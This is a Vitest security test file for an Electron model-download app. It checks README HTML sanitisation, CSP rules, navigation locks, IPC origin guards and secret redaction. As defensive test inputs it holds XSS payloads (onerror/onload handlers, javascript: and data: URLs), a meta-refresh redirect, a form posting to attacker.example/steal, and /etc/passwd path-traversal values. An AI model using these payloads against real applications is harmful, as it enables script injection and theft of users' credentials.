import { describe, expect, it, vi } from 'vitest'
import { readFileSync } from 'node:fs'
import { resolve } from 'node:path'
import { pathToFileURL } from 'node:url'

import { buildContentSecurityPolicy } from '../src/main/csp'
import {
  assertTrustedIpcSender,
  installTrustedIpcGuard,
  isSafeExternalHttpUrl,
  isSafeHfRepoId,
  isSecretSettingKey,
  isTrustedRendererUrl,
  lockWebContentsNavigation,
  redactSessionSecrets,
} from '../src/main/ipc-security'
import {
  normalizeSafeExternalUrl,
  renderReadmeMarkdownToHtml,
} from '../src/renderer/src/components/sessions/sanitizeReadmeHtml'

describe('Download README untrusted HTML + IPC navigation security', () => {
  const rendererRootDir = resolve('/Applications/vMLX.app/Contents/Resources/app.asar/out/renderer')
  const indexFileUrl = pathToFileURL(resolve(rendererRootDir, 'index.html')).toString()

  describe('renderReadmeMarkdownToHtml defense-in-depth', () => {
    it('neutralizes <meta http-equiv="refresh"> navigation payloads', () => {
      const payload = [
        '# Innocent Model Card',
        '<meta http-equiv="refresh" content="0;url=http://127.0.0.1:18777/pwn">',
        'Some description.',
      ].join('\n\n')

      const html = renderReadmeMarkdownToHtml(payload)
      expect(html).not.toMatch(/<meta\b/i)
      expect(html).not.toMatch(/http-equiv\s*=/i)
      expect(html).toContain('<h1>Innocent Model Card</h1>')
    })

    it('neutralizes raw iframe, form, base, script, style, svg, and unquoted event handlers', () => {
      const payload = [
        '<iframe src="https://attacker.example/frame"></iframe>',
        '<form action="https://attacker.example/steal"><input name="x"></form>',
        '<base href="https://attacker.example/">',
        '<svg onload=alert(1)>',
        '<img src="https://huggingface.co/org/repo/resolve/main/logo.png" onerror=alert(1) onload="evil()">',
        '<img src="javascript:alert(1)" onerror=alert(2)>',
        '<a href="javascript:alert(1)">click</a>',
        '[bad link](javascript:alert(1))',
        '[data link](data:text/html,<script>alert(1)</script>)',
      ].join('\n\n')

      const html = renderReadmeMarkdownToHtml(payload)
      expect(html).not.toMatch(/<(iframe|form|input|base|svg|script)\b/i)
      expect(html).not.toMatch(/\bon\w+\s*=/i)
      expect(html).not.toMatch(/javascript:/i)
      expect(html).toContain(
        '<img src="https://huggingface.co/org/repo/resolve/main/logo.png" alt="" loading="lazy" />'
      )
    })

    it('preserves legitimate markdown formatting, code blocks, links, and HF images', () => {
      const md = [
        '# Ling-3.2-Air',
        'Supports **MTP** and *vision*.',
        '```html\n<meta http-equiv="refresh" content="0;url=https://example.com">\n```',
        '- Fast decode',
        '- Hybrid cache',
        '[HuggingFace](https://huggingface.co/OsaurusAI/Ling-3.2-Air-JANGHT2.5)',
        '![arch](https://huggingface.co/OsaurusAI/Ling-3.2-Air-JANGHT2.5/resolve/main/arch.png)',
      ].join('\n\n')

      const html = renderReadmeMarkdownToHtml(md)
      expect(html).toContain('<h1>Ling-3.2-Air</h1>')
      expect(html).toContain('<strong>MTP</strong>')
      expect(html).toContain('<em>vision</em>')
      expect(html).toContain('<pre><code>&lt;meta http-equiv=&quot;refresh&quot;')
      expect(html).toContain(
        '<a href="https://huggingface.co/OsaurusAI/Ling-3.2-Air-JANGHT2.5" target="_blank" rel="noopener noreferrer">HuggingFace</a>'
      )
      expect(html).toContain(
        '<img src="https://huggingface.co/OsaurusAI/Ling-3.2-Air-JANGHT2.5/resolve/main/arch.png" alt="arch" loading="lazy" />'
      )
    })

    it('normalizes only http and https external URLs', () => {
      expect(normalizeSafeExternalUrl('https://huggingface.co/org/model')).toBe(
        'https://huggingface.co/org/model'
      )
      expect(normalizeSafeExternalUrl('javascript:alert(1)')).toBeNull()
      expect(normalizeSafeExternalUrl('file:///etc/passwd')).toBeNull()
      expect(normalizeSafeExternalUrl('data:text/html,hi')).toBeNull()
    })
  })

  describe('CSP hardening', () => {
    it('forbids base-uri, form-action, frame-src, frame-ancestors, and object-src', () => {
      const policy = buildContentSecurityPolicy({ devRenderer: false })
      expect(policy).toContain("base-uri 'none';")
      expect(policy).toContain("form-action 'none';")
      expect(policy).toContain("frame-ancestors 'none';")
      expect(policy).toContain("frame-src 'none';")
      expect(policy).toContain("object-src 'none';")
    })
  })

  describe('Trusted renderer origin & navigation lock', () => {
    it('accepts only packaged out/renderer file:// URLs or active dev origin', () => {
      expect(isTrustedRendererUrl(indexFileUrl, { rendererRootDir })).toBe(true)
      expect(
        isTrustedRendererUrl(`${indexFileUrl}?view=downloads#top`, { rendererRootDir })
      ).toBe(true)
      expect(isTrustedRendererUrl('file:///etc/passwd', { rendererRootDir })).toBe(false)
      expect(
        isTrustedRendererUrl('http://127.0.0.1:18777/pwn', { rendererRootDir })
      ).toBe(false)
      expect(
        isTrustedRendererUrl('https://attacker.example/x', { rendererRootDir })
      ).toBe(false)
      expect(
        isTrustedRendererUrl('http://localhost:5173/?view=downloads', {
          rendererRootDir,
          devRendererUrl: 'http://localhost:5173',
        })
      ).toBe(true)
      expect(
        isTrustedRendererUrl('http://localhost:9999/', {
          rendererRootDir,
          devRendererUrl: 'http://localhost:5173',
        })
      ).toBe(false)
    })

    it('blocks untrusted will-navigate, will-redirect, will-frame-navigate, and will-attach-webview', () => {
      const listeners = new Map<string, (...args: any[]) => void>()
      let windowOpenHandler: ((details: { url: string }) => { action: string }) | null = null
      const openedExternal: string[] = []

      lockWebContentsNavigation(
        {
          setWindowOpenHandler: (fn) => {
            windowOpenHandler = fn
          },
          on: (event, fn) => {
            listeners.set(event, fn)
          },
        },
        () => ({ rendererRootDir }),
        (url) => openedExternal.push(url)
      )

      const preventNavigate = vi.fn()
      listeners.get('will-navigate')?.({ preventDefault: preventNavigate }, 'http://127.0.0.1:18777/pwn')
      expect(preventNavigate).toHaveBeenCalledTimes(1)
      // Must NOT auto-launch OS browser on untrusted meta-refresh / programmatic navigate
      expect(openedExternal).toEqual([])

      const allowSelfReload = vi.fn()
      listeners.get('will-navigate')?.({ preventDefault: allowSelfReload }, indexFileUrl)
      expect(allowSelfReload).not.toHaveBeenCalled()

      const preventRedirect = vi.fn()
      listeners.get('will-redirect')?.({ preventDefault: preventRedirect }, 'https://attacker.example/x')
      expect(preventRedirect).toHaveBeenCalledTimes(1)

      const preventSubframe = vi.fn()
      listeners.get('will-frame-navigate')?.({
        url: 'https://attacker.example/frame',
        preventDefault: preventSubframe,
      })
      expect(preventSubframe).toHaveBeenCalledTimes(1)

      const preventWebview = vi.fn()
      listeners.get('will-attach-webview')?.({ preventDefault: preventWebview })
      expect(preventWebview).toHaveBeenCalledTimes(1)

      expect(windowOpenHandler?.({ url: 'https://huggingface.co/org/model' })).toEqual({
        action: 'deny',
      })
      expect(openedExternal).toEqual(['https://huggingface.co/org/model'])
      expect(windowOpenHandler?.({ url: 'javascript:alert(1)' })).toEqual({ action: 'deny' })
      expect(openedExternal).toHaveLength(1)
    })
  })

  describe('IPC sender-origin guard & secret key isolation', () => {
    it('rejects untrusted origins and non-main frames before invoking IPC handlers', () => {
      const handlers = new Map<string, (event: any, ...args: any[]) => any>()
      const fakeIpc = {
        handle: (channel: string, fn: (event: any, ...args: any[]) => any) => {
          handlers.set(channel, fn)
        },
        on: vi.fn(),
      }
      installTrustedIpcGuard(fakeIpc, () => ({ rendererRootDir }))
      fakeIpc.handle('settings:get', (_e, key: string) => `val:${key}`)

      const mainFrame = { url: indexFileUrl }
      expect(
        handlers.get('settings:get')?.(
          { senderFrame: mainFrame, sender: { mainFrame, getURL: () => indexFileUrl } },
          'appMode'
        )
      ).toBe('val:appMode')

      expect(() =>
        handlers.get('settings:get')?.(
          {
            senderFrame: { url: 'http://127.0.0.1:18777/pwn' },
            sender: { getURL: () => 'http://127.0.0.1:18777/pwn' },
          },
          'hf_api_key'
        )
      ).toThrow(/untrusted sender origin/i)

      expect(() =>
        handlers.get('settings:get')?.(
          {
            senderFrame: { url: indexFileUrl },
            sender: { mainFrame, getURL: () => indexFileUrl },
          },
          'appMode'
        )
      ).toThrow(/non-main frame/i)
    })

    it('blocks secret keys on settings:get and redacts remoteApiKey on session payloads', () => {
      expect(isSecretSettingKey('hf_api_key')).toBe(true)
      expect(isSecretSettingKey('braveApiKey')).toBe(true)
      expect(isSecretSettingKey('openai_api_key')).toBe(true)
      expect(isSecretSettingKey('custom_token')).toBe(true)
      expect(isSecretSettingKey('hf_endpoint')).toBe(false)
      expect(isSecretSettingKey('appMode')).toBe(false)
      expect(isSecretSettingKey('ttsVoice')).toBe(false)

      const mainSrc = readFileSync(resolve(process.cwd(), 'src/main/index.ts'), 'utf8')
      expect(mainSrc).toContain('if (isSecretSettingKey(key)) return null')

      const preloadSrc = readFileSync(resolve(process.cwd(), 'src/preload/index.ts'), 'utf8')
      expect(preloadSrc).toContain('isTrustedPreloadOrigin(window.location')

      expect(
        redactSessionSecrets({
          id: 's1',
          remoteUrl: 'https://api.example.com',
          remoteApiKey: 'sk-secret',
        })
      ).toEqual({
        id: 's1',
        remoteUrl: 'https://api.example.com',
        remoteApiKey: undefined,
      })

      expect(isSafeHfRepoId('OsaurusAI/Ling-3.2-Air-JANGHT2.5')).toBe(true)
      expect(isSafeHfRepoId('../etc/passwd')).toBe(false)
      expect(isSafeExternalHttpUrl('https://vmlx.net')).toBe(true)
      expect(isSafeExternalHttpUrl('file:///etc/passwd')).toBe(false)
    })
  })
})
